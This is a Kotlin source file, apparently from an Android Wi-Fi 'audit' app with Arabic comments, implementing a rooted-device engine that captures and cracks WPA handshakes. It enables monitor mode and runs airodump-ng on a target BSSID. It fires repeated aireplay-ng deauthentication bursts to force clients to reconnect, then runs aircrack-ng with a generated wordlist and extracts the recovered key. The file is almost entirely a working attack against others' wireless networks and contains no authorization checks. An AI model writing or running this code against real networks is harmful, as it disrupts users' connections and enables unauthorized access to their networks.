<![CDATA[package com.rsvx7.wifiaudit.core

import com.rsvx7.wifiaudit.data.KeyCandidate
import com.rsvx7.wifiaudit.data.WifiNetwork
import java.io.File

/**
 * محرك الالتقاط والفك عبر aircrack-ng.
 * يعمل فقط على أجهزة root تدعم monitor mode.
 */
object CaptureEngine {

    private const val CAPTURE_SECONDS = 40
    private const val DEAUTH_BURSTS = 6

    fun hasTools(): Boolean = Shell.hasAircrack()

    private fun basePath(net: WifiNetwork): String =
        "${Shell.workDir()}/cap_${net.bssid.replace(":", "")}"

    fun writeWordlist(candidates: List<KeyCandidate>): String {
        Shell.prepareDir()
        val f = File("${Shell.workDir()}/wordlist.txt")
        f.writeText(candidates.joinToString("\n") { it.value })
        return f.absolutePath
    }

    /** يلتقط مصافحة WPA ويرجع مسار الملف، أو null عند الفشل. */
    fun capture(net: WifiNetwork, log: (String) -> Unit): String? {
        if (!Shell.hasRoot()) {
            log("✗ صلاحية root مطلوبة للالتقاط")
            return null
        }
        if (!hasTools()) {
            log("✗ aircrack-ng غير مثبّت على الجهاز")
            return null
        }

        Shell.prepareDir()
        val iface = Shell.enableMonitor()
        if (iface == null) {
            log("✗ تعذّر تفعيل وضع المراقبة (monitor mode)")
            return null
        }
        log("✓ وضع المراقبة مفعّل على $iface")

        val base = basePath(net)
        File("$base-01.cap").delete()

        val cmd = "airodump-ng --bssid ${net.bssid} -c ${net.channel} " +
            "-w $base --output-format pcap $iface"
        log("→ airodump-ng على ${net.ssid} (ch${net.channel})")

        val worker = Thread {
            val r = Shell.run(cmd, CAPTURE_SECONDS)
            log("airodump: ${r.out.takeLast(400)}")
        }
        worker.isDaemon = true
        worker.start()

        Thread.sleep(3500)
        for (i in 1..DEAUTH_BURSTS) {
            val d = Shell.run("aireplay-ng --deauth 4 -a ${net.bssid} $iface", 12)
            log("→ deauth #$i ${if (d.code == 0) "ok" else "?"}")
            Thread.sleep(4500)
        }

        worker.join((CAPTURE_SECONDS + 8) * 1000L)
        Shell.disableMonitor()

        val cap = File("$base-01.cap")
        if (!cap.exists() || cap.length() < 512) {
            log("✗ لم يُنتج ملف التقاط صالح")
            return null
        }
        log("✓ ملف الالتقاط: ${cap.absolutePath} (${cap.length()} بايت)")
        return cap.absolutePath
    }

    /** يفك الملف بقاموس المرشّحين. يرجع المفتاح أو null. */
    fun crack(
        capPath: String,
        net: WifiNetwork,
        candidates: List<KeyCandidate>,
        log: (String) -> Unit
    ): String? {
        if (!hasTools()) {
            log("✗ aircrack-ng غير مثبّت")
            return null
        }
        val wordlist = writeWordlist(candidates)
        log("→ فك التشفير بـ ${candidates.size} مرشّح")

        val r = Shell.run("aircrack-ng -a2 -b ${net.bssid} -w $wordlist \"$capPath\"", 120)
        log(r.out.takeLast(700))

        val found = Regex("KEY FOUND!\\s*\\[\\s*(.+?)\\s*\\]").find(r.out)
        return found?.groupValues?.get(1)
    }

    fun listCaptures(): List<File> {
        val dir = File(Shell.workDir())
        if (!dir.exists()) return emptyList()
        return dir.listFiles { f -> f.name.endsWith(".cap") }?.toList() ?: emptyList()
    }
}
]]>